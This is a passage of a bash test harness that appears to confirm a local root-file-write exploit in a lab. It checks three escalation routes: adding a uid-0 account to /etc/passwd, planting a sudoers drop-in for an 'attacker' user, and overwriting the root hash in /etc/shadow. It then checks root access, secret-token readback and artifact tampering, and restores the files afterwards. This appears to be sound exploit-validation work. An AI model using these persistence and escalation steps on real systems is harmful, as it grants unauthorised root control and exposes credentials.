    echo "passwd_restored_sha=$(sha256sum /etc/passwd 2>/dev/null | cut -d' ' -f1)"
    echo "passwd_backup_sha=$(sudo sha256sum "$R3D/passwd.bak" 2>/dev/null | cut -d' ' -f1)"
    echo "shadow_restored_sha=$(sudo sha256sum /etc/shadow 2>/dev/null | cut -d' ' -f1)"
    echo "=== comm/root output (path factor)"
    echo "comm=$(sudo cat /proc/$PID/comm 2>/dev/null)"
    grep -a 'Output File' "$LOGD/passwd-root.log" 2>/dev/null
    grep -a 'Trace written' "$LOGD/passwd-root.log" 2>/dev/null
  } | tee "$LOGD/passwd-gather.log"

  # ---- flags ----
  if [ -s "$LOGD/passwd-live.bin" ] && [ "$(stat -c %s "$LOGD/passwd-live.bin")" -gt 5000 ] && head -c 8 "$LOGD/passwd-live.bin" | grep -aq 'Nettrace'; then flag pw.file yes; else flag pw.file no; fi
  if [ "$added" = "1" ] && [ "$removed" = "0" ] && grep -a -q '^+r3root:\$6\$[^:]*:0:0:' "$LOGD/passwd-valid.diff" 2>/dev/null; then flag pw.line yes; else flag pw.line no; fi
  if [ "$(grep -c '^[+-][^+-]' "$LOGD/getent.diff" 2>/dev/null || true)" = "1" ] && grep -a -q '^+r3root$' "$LOGD/getent.diff" 2>/dev/null; then flag pw.nss_complete yes; else flag pw.nss_complete no; fi
  if [ "$(grep -a -c '^root:x:0:0:root:/root:/bin/bash$' "$LOGD/passwd-live.bin" 2>/dev/null || true)" = "1" ]; then flag pw.root_entry_intact yes; else flag pw.root_entry_intact no; fi
  if [ "$(cat "$LOGD/pw-shadow-during.sha256" 2>/dev/null)" = "$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)" ]; then flag pw.shadow_untouched yes; else flag pw.shadow_untouched no; fi
  [ "$(cat "$LOGD/calib-id" 2>/dev/null)" = "3001" ] && flag pw.calib_uid yes || flag pw.calib_uid no
  if grep -a -q 'SU_ROOT_OK' "$LOGD/pw-su.log" 2>/dev/null; then flag pw.root_ok yes; else flag pw.root_ok no; fi
  [ "$(cat "$LOGD/su-id" 2>/dev/null)" = "0" ] && flag pw.uid0 yes || flag pw.uid0 no
  [ "$(cat "$LOGD/login-id" 2>/dev/null)" = "0" ] && flag pw.login_uid0 yes || flag pw.login_uid0 no
  local rb tok
  rb=$(sha256sum "$LOGD/readback" 2>/dev/null | cut -d' ' -f1)
  tok=$(sudo sha256sum "$R3D/ci_token" 2>/dev/null | cut -d' ' -f1)
  if [ -n "$rb" ] && [ "$rb" = "$tok" ]; then flag pw.readback_match yes; else flag pw.readback_match no; fi
  if [ "$(sudo sha256sum /tmp/r3/stage/build.txt 2>/dev/null | cut -d' ' -f1)" != "$(sudo cat /tmp/r3/stage/before.sha256 2>/dev/null)" ] && sudo grep -a -q 'R3_PIPELINE_TAMPER' /tmp/r3/stage/build.txt 2>/dev/null; then flag pw.artifact_tampered yes; else flag pw.artifact_tampered no; fi
  sudo -u attacker cat "$R3D/ci_token" >/dev/null 2>&1 && flag pw.attacker_denied no || flag pw.attacker_denied yes
  [ "$(sudo cat "$R3D/root_marker" 2>/dev/null)" = "0" ] && flag pw.root_marker yes || flag pw.root_marker no
  say "arm:passwd:done file=$(rflag pw.file) line=$(rflag pw.line) nss=$(rflag pw.nss_complete) calib=$(rflag pw.postwrite_calib) login=$(rflag pw.login_root) root=$(rflag pw.root_ok) uid0=$(rflag pw.uid0) readback=$(rflag pw.readback_match) artifact=$(rflag pw.artifact_tampered) shadow_untouched=$(rflag pw.shadow_untouched) restored=$(rflag pw.restored)"
  arm_gather_common "$mode" "$d" "$tgt"
}

# ---------------------------------------------------------------------------
# A2 — SUDOERS: new drop-in file (nothing pre-existing destroyed), strict parser.
arm_sudoers() {
  local mode=sudoers d=/tmp/dhcS tgt=/etc/sudoers.d/e151r3
  say "arm:sudoers:start"
  rm -f "$LOGD"/sudo-*.log "$LOGD"/sudo-*-go "$LOGD"/sudo-*-done "$LOGD/sudoers-restore-now" "$LOGD/sudoers-restored" "$LOGD/sudoers-stat.txt" "$LOGD/sudoers-written"
  sudo rm -f "$tgt" 2>/dev/null
  # The live file is not readable by the runner (/etc/sudoers.d is 0750) and a
  # sudo read is impossible while the file is invalid, so a root watchdog
  # snapshots it, then removes it (sudo recovers immediately).
  sudo nohup bash -c "for i in \$(seq 1 120); do [ -f $LOGD/sudoers-restore-now ] && break; sleep 1; done; stat -c '%U:%G %a %s %y %n' $tgt > $LOGD/sudoers-stat.txt 2>&1; cp $tgt $LOGD/sudoers-written 2>/dev/null; chmod 644 $LOGD/sudoers-written 2>/dev/null; rm -f $tgt; touch $LOGD/sudoers-restored; echo SUDOERS_WATCHDOG=\$(date -u +%Y-%m-%dT%H:%M:%SZ) >> $R3D/watchdog.txt" > "$LOGD/sudoers-watchdog.log" 2>&1 &
  start_driver sudo-probe sudo root "$SU_PW" 'id -u' "$LOGD/sudo.log" "$LOGD/sudo-go" "$LOGD/sudo-done"
  arm_prepare "$mode" "$d" "$LOGD/line-sudoers.txt" single "$tgt" /tmp/dhcS/x
  arm_root "$mode"

  # The file now exists: every sudo invocation is expected to fail until removal.
  sudo -n true > "$LOGD/sudo-runner.out" 2>&1; local src=$?
  echo "SUDO_RUNNER_RC=$src" >> "$LOGD/sudo-runner.out"
  cat "$LOGD/sudo-runner.out"
  touch "$LOGD/sudo-go"; wait_file "$LOGD/sudo-done" 45; sleep 0.2
  touch "$LOGD/sudoers-restore-now"; wait_file "$LOGD/sudoers-restored" 30; sleep 1
  sudo -n true >/dev/null 2>&1 && flag sudo.restored yes || flag sudo.restored no
  cat "$LOGD/sudoers-stat.txt" 2>/dev/null
  head -c 48 "$LOGD/sudoers-written" 2>/dev/null | od -An -tx1 | head -3
  grep -a -n -m1 '^attacker ALL' "$LOGD/sudoers-written" 2>/dev/null | cut -c1-200
  {
    echo "=== SUDOERS drop-in arm"
    echo "--- live file stat (captured by the root watchdog before removal)"; cat "$LOGD/sudoers-stat.txt" 2>/dev/null
    echo "--- written file content (root snapshot)"; head -c 48 "$LOGD/sudoers-written" 2>/dev/null | od -An -tx1 | head -3; grep -a -n -m1 '^attacker ALL' "$LOGD/sudoers-written" 2>/dev/null | cut -c1-200
    echo "--- sudo (runner) verdict"; cat "$LOGD/sudo-runner.out" 2>/dev/null
    echo "--- attacker sudo probe"; cat "$LOGD/sudo.log" 2>/dev/null; cat "$LOGD/driver-sudo-probe.out" 2>/dev/null
    echo "--- after watchdog removal: sudo -n true rc=$(sudo -n true >/dev/null 2>&1; echo $?)"
  } | tee "$LOGD/sudoers-gather.log"
  if [ -s "$LOGD/sudoers-written" ]; then flag sudo.file yes; else flag sudo.file no; fi
  if grep -a -q 'parse error\|syntax error\|no valid sudoers' "$LOGD/sudo-runner.out" "$LOGD/sudo.log" 2>/dev/null; then flag sudo.rejected yes; else flag sudo.rejected no; fi
  if grep -a -q 'SUDO_RC=0' "$LOGD/sudo.log" 2>/dev/null; then flag sudo.root_exec yes; else flag sudo.root_exec no; fi
  say "arm:sudoers:done file=$(rflag sudo.file) rejected=$(rflag sudo.rejected) root_exec=$(rflag sudo.root_exec) restored=$(rflag sudo.restored)"
  arm_gather_common "$mode" "$d" "$tgt"
  sudo rm -f "$tgt" 2>/dev/null
}

# ---------------------------------------------------------------------------
# A3 — SHADOW: the R2 destructive write, then repaired from /etc/shadow-.
arm_shadow() {
  local mode=shadow d=/tmp/dhcD tgt=/etc/shadow
  say "arm:shadow:start"
  rm -f "$LOGD"/sh-*.log "$LOGD"/sh-*-go "$LOGD"/sh-*-done "$LOGD/sh-restore-now" "$LOGD/sh-restored" "$LOGD/shadow-uid"
  sudo rm -f "$R3D/shadow-repaired" 2>/dev/null
  arm_prepare "$mode" "$d" "$LOGD/line-shadow.txt" single "$tgt" /tmp/dhcD/x
  start_driver sh-su su root "$SU_PW" 'sh /tmp/r3/repair-shadow.sh' "$LOGD/sh-su.log" "$LOGD/sh-su-go" "$LOGD/sh-su-done"
  start_driver sh-calib su r3calib "$CALIB_PW" 'id -u > /tmp/r3/shadow-calib-id; echo R3_SHADOW_CALIB_OK' "$LOGD/sh-calib.log" "$LOGD/sh-calib-go" "$LOGD/sh-calib-done"
  sudo nohup bash -c "for i in \$(seq 1 240); do [ -f $LOGD/sh-restore-now ] && break; sleep 1; done; cp $R3D/shadow.bak /etc/shadow; chmod 640 /etc/shadow; chown root:shadow /etc/shadow; touch $LOGD/sh-restored; echo SHADOW_WATCHDOG=\$(date -u +%Y-%m-%dT%H:%M:%SZ) >> $R3D/watchdog.txt" > "$LOGD/sh-watchdog.log" 2>&1 &
  say "arm:shadow:watchdog up"
  arm_root "$mode"
  sudo stat -c 'shadow_written %U:%G %a %s %y' /etc/shadow 2>&1
  sudo grep -a -n -m1 '^root:\$6\$' /etc/shadow 2>/dev/null | cut -c1-200
  touch "$LOGD/sh-su-go"; wait_file "$LOGD/sh-su-done" 75; sleep 0.3
  grep -a -q 'R3_SHADOW_REPAIRED' "$LOGD/sh-su.log" 2>/dev/null && flag sh.repaired yes || flag sh.repaired no
  local sh_add=0 sh_del=0 sh_lines=0
  if [ -f "$R3D/shadow-repaired" ]; then
    sudo diff -u "$R3D/shadow.bak" "$R3D/shadow-repaired" > "$LOGD/shadow-diff.txt" 2>&1 || true
    sh_add=$(grep -c '^+[^+]' "$LOGD/shadow-diff.txt" 2>/dev/null || true)
    sh_del=$(grep -c '^-[^-]' "$LOGD/shadow-diff.txt" 2>/dev/null || true)
    sh_lines=$(wc -l < "$LOGD/shadow-diff.txt" 2>/dev/null)
    echo "shadow_diff added=$sh_add removed=$sh_del lines=$sh_lines"
    cat "$LOGD/shadow-diff.txt"
    cat "$LOGD/shadow-diff.txt" | grep -E '^[+-]root:' | cut -c1-160
  fi
  if [ "$sh_add" = "1" ] && [ "$sh_del" = "1" ] && [ "$(grep -c '^[+-]root:' "$LOGD/shadow-diff.txt" 2>/dev/null || true)" = "2" ]; then flag sh.min_diff yes; else flag sh.min_diff no; fi
  [ "$(cat "$LOGD/shadow-uid" 2>/dev/null)" = "0" ] && flag sh.uid0 yes || flag sh.uid0 no
  touch "$LOGD/sh-calib-go"; wait_file "$LOGD/sh-calib-done" 60; sleep 0.2
  grep -a -q 'R3_SHADOW_CALIB_OK' "$LOGD/sh-calib.log" 2>/dev/null && flag sh.calib_yes || flag sh.calib_no
  [ "$(cat "$LOGD/shadow-calib-id" 2>/dev/null)" = "3001" ] && flag sh.calib_uid yes || flag sh.calib_uid no
  touch "$LOGD/sh-restore-now"; wait_file "$LOGD/sh-restored" 45; sleep 1
  [ "$(sudo sha256sum /etc/shadow | cut -d' ' -f1)" = "$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)" ] && flag sh.restored yes || flag sh.restored no
  {
    echo "=== SHADOW destructive-write + repair arm"
    echo "--- su root transcript (uid 2001, password redacted)"; cat "$LOGD/sh-su.log" 2>/dev/null
    echo "--- su r3calib after repair"; cat "$LOGD/sh-calib.log" 2>/dev/null
    echo "--- repaired shadow diff vs baseline"; cat "$LOGD/shadow-diff.txt" 2>/dev/null
    echo "--- repaired sha=$(sudo sha256sum "$R3D/shadow-repaired" 2>/dev/null | cut -d' ' -f1) baseline_sha=$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)"
    echo "--- entries: baseline=$(sudo grep -c . "$R3D/shadow.bak" 2>/dev/null) repaired=$(sudo grep -c . "$R3D/shadow-repaired" 2>/dev/null)"
  } | tee "$LOGD/shadow-gather.log"
  say "arm:shadow:done repaired=$(rflag sh.repaired) uid0=$(rflag sh.uid0) calib=$(rflag sh.calib_yes) restored=$(rflag sh.restored)"
}

# ---------------------------------------------------------------------------
arms() {
  SU_PW=$(cat "$LOGD/su_pw" 2>/dev/null || true)
  say "arms:start su_pw_len=${#SU_PW} passwd_line_sha=$(sha256sum "$LOGD/line-r3root.txt" 2>/dev/null | cut -d' ' -f1)"
  arm_control control0 /tmp/dhcC dotnet ""
  arm_control control1 /tmp/dhcC1 /tmp/dhcC1/x "-o /root/explicit.nettrace"
  arm_passwd
  arm_sudoers
  arm_shadow
  # capture the pre-teardown shas (defect-3 fix: assert here, not after userdel)
  sha256sum /etc/passwd | cut -d' ' -f1 > "$LOGD/passwd-preT.sha256"
  sudo sha256sum /etc/shadow | cut -d' ' -f1 > "$LOGD/shadow-preT.sha256"
  say "arms:done"
}

# ---------------------------------------------------------------------------
verdict() {
  local v=0 b=0
  a() { echo "R3_ASSERT|$1|$2"; }
  eq() { [ "$(rflag "$2")" = "$3" ] && a "$1" PASS || { a "$1" FAIL; v=$((v+1)); }; }
  ge() { [ "$(rflag "$2")" = "$3" ] && a "$1" PASS || { a "$1" UNMEASURED; b=$((b+1)); }; }

  eq CTRL0_NO_ROOT_WRITE    control0.no_root_write yes
  eq CTRL0_SU_DENIED        control0.su_denied yes
  eq CTRL0_PASSWD_UNCHANGED control0.passwd_unchanged yes
  eq CTRL0_SHADOW_UNCHANGED control0.shadow_unchanged yes
  eq CTRL1_NO_ROOT_WRITE    control1.no_root_write yes
  eq CTRL1_OFLAG_PATH       control1.oflag_path yes
  eq CTRL1_SU_DENIED        control1.su_denied yes
  eq CTRL1_PASSWD_UNCHANGED control1.passwd_unchanged yes

  # fixed SSH assertion: no sshd binary/process and no sshd-owned :22 listener
  local sshd_bin sshd_procs sshd_lis
  sshd_bin=$(command -v sshd || echo none)
  sshd_procs=$(pgrep -a sshd 2>/dev/null | wc -l)
  sshd_lis=$(sudo ss -ltnp 2>/dev/null | grep ':22 ' | grep -c 'sshd' || true)
  echo "R3_SSH|bin=$sshd_bin|procs=$sshd_procs|sshd_listeners=$sshd_lis|port22_sockets=$(ss -ltn 2>/dev/null | grep -c ':22 ' || true)"
  sudo ss -ltnp 2>/dev/null | grep ':22 ' || echo "R3_SSH|no :22 listener"
  if [ "$sshd_bin" = "none" ] && [ "$sshd_procs" -eq 0 ] && [ "$sshd_lis" -eq 0 ]; then a SSH_ABSENT_FIXED PASS; else a SSH_ABSENT_FIXED FAIL; v=$((v+1)); fi

  eq PASSWD_FILE_WRITTEN       pw.file yes
  eq PASSWD_ADDITIVE_LINE      pw.line yes
  eq PASSWD_NSS_VIEW_COMPLETE  pw.nss_complete yes
  eq PASSWD_ROOT_ENTRY_INTACT  pw.root_entry_intact yes
  eq PASSWD_SHADOW_UNTOUCHED   pw.shadow_untouched yes
  eq PASSWD_SUDO_STILL_WORKS   pw.sudo_ok yes
  case "$(rflag su.instrument)" in
    calib_ok) a SU_INSTRUMENT_CALIBRATED PASS ;;
    calib_failed) a SU_INSTRUMENT_CALIBRATED FAIL; v=$((v+1)) ;;
    *) a SU_INSTRUMENT_CALIBRATED UNMEASURED; b=$((b+1)) ;;
  esac
  eq PASSWD_CALIB_AFTER_WRITE  pw.postwrite_calib yes
  eq PASSWD_CALIB_UID          pw.calib_uid yes
  eq PASSWD_SUROOT_LOCKED      pw.suroot_locked yes
  eq PASSWD_SU_ROOT            pw.root_ok yes
  eq PASSWD_ROOT_UID0          pw.uid0 yes
  eq PASSWD_TOKEN_READBACK     pw.readback_match yes
  eq PASSWD_ARTIFACT_TAMPER    pw.artifact_tampered yes
  eq PASSWD_ATTACKER_DENIED    pw.attacker_denied yes
  eq PASSWD_ROOT_MARKER_ROOT   pw.root_marker yes
  eq PASSWD_RESTORED           pw.restored yes
  local lg; lg=$(rflag pw.login_root)
  case "$lg" in
    yes) [ "$(rflag pw.login_uid0)" = "yes" ] && a LOGIN_SECOND_AUTHENTICATOR PASS || { a LOGIN_SECOND_AUTHENTICATOR UNMEASURED; b=$((b+1)); } ;;
    blocked) a LOGIN_SECOND_AUTHENTICATOR BLOCKED ;;
    *) a LOGIN_SECOND_AUTHENTICATOR UNMEASURED; b=$((b+1)) ;;
  esac

  eq SUDOERS_FILE_WRITTEN  sudo.file yes
  [ "$(rflag sudo.rejected)" = yes ] && a SUDOERS_PARSER_REJECTED PASS || { a SUDOERS_PARSER_REJECTED UNMEASURED; b=$((b+1)); }
  [ "$(rflag sudo.root_exec)" = no ] && a SUDOERS_ROOT_EXEC BLOCKED || { a SUDOERS_ROOT_EXEC FAIL; v=$((v+1)); }
  eq SUDOERS_SUDO_RESTORED sudo.restored yes

  eq SHADOW_SU_ROOT          sh.repaired yes
  eq SHADOW_UID0             sh.uid0 yes
  eq SHADOW_REPAIR_CALIB     sh.calib_yes yes
  eq SHADOW_REPAIR_CALIB_UID sh.calib_uid yes
  eq SHADOW_MINIMAL_DIFF     sh.min_diff yes
  eq SHADOW_RESTORED         sh.restored yes
  # defect-3 fix: the pre-teardown shas are compared here, before userdel
  [ "$(cat "$LOGD/passwd-preT.sha256" 2>/dev/null)" = "$(cat "$LOGD/passwd-before.sha256" 2>/dev/null)" ] && a PASSWD_BASELINE_PRE_TEARDOWN PASS || { a PASSWD_BASELINE_PRE_TEARDOWN FAIL; v=$((v+1)); }
  [ "$(cat "$LOGD/shadow-preT.sha256" 2>/dev/null)" = "$(cat "$LOGD/shadow-before.sha256" 2>/dev/null)" ] && a SHADOW_BASELINE_PRE_TEARDOWN PASS || { a SHADOW_BASELINE_PRE_TEARDOWN FAIL; v=$((v+1)); }

  # calibration markers are root-only: checked with sudo (defect-1 fix)
  if sudo test -f "$R3D/root_marker" && [ "$(sudo cat "$R3D/root_marker" 2>/dev/null)" = "0" ]; then a ROOT_ONLY_MARKER_READ_PASS PASS; else a ROOT_ONLY_MARKER_READ_PASS FAIL; v=$((v+1)); fi
  if sudo test -f "$R3D/passwd-written" && sudo test -s "$R3D/passwd-written"; then a ROOT_ONLY_EVIDENCE_READ_PASS PASS; else a ROOT_ONLY_EVIDENCE_READ_PASS FAIL; v=$((v+1)); fi

  case "$(rflag pw.root_ok)" in
    yes) [ "$v" -eq 0 ] && echo "R3_VERDICT=PASS" || echo "R3_VERDICT=FAIL" ;;
    *) [ "$v" -eq 0 ] && echo "R3_VERDICT=MEASURED_NO_ROOT" || echo "R3_VERDICT=FAIL" ;;
  esac
  echo "R3_COUNTS|fail=$v|unmeasured=$b"
}

# ---------------------------------------------------------------------------
teardown() {
  say "teardown:start"
  kill_watchdogs
  # lab restores (idempotent; the armed watchdogs also do this on trigger)
  sudo test -f "$R3D/passwd.bak" && sudo cp "$R3D/passwd.bak" /etc/passwd
  sudo test -f "$R3D/shadow.bak" && sudo cp "$R3D/shadow.bak" /etc/shadow
  sudo chmod 644 /etc/passwd; sudo chown root:root /etc/passwd
  sudo chmod 640 /etc/shadow; sudo chown root:shadow /etc/shadow
  sudo rm -f /etc/sudoers.d/e151r3 /etc/ld.so.preload
  kill_attacker
  kill_drivers
  sudo userdel -r r3calib >/dev/null 2>&1 || true
  sudo userdel -r r3root >/dev/null 2>&1 || true
  sudo userdel -r attacker >/dev/null 2>&1 || true
  sudo rm -rf "$R3D" /tmp/r3 /tmp/dhcP /tmp/dhcS /tmp/dhcD /tmp/dhcC /tmp/dhcC1 /tmp/comm-build /tmp/comm-obj
  say "teardown:preload=$([ -e /etc/ld.so.preload ] && echo present || echo absent) sudoers=[$([ -e /etc/sudoers.d/e151r3 ] && echo present || echo absent)] passwd_sha_after_cleanup=$(sha256sum /etc/passwd 2>/dev/null | cut -d' ' -f1) shadow_sha_after_cleanup=$(sudo sha256sum /etc/shadow 2>/dev/null | cut -d' ' -f1) NOTE=post-userdel,not an attack assertion"
  say "teardown:done"
}

case "${1:-}" in
  setup) setup ;;
  env) env_probe ;;
  arms) arms ;;
  verdict) verdict ;;
  teardown) teardown ;;
  *) echo "usage: $0 setup|env|arms|verdict|teardown" >&2; exit 2 ;;
esac
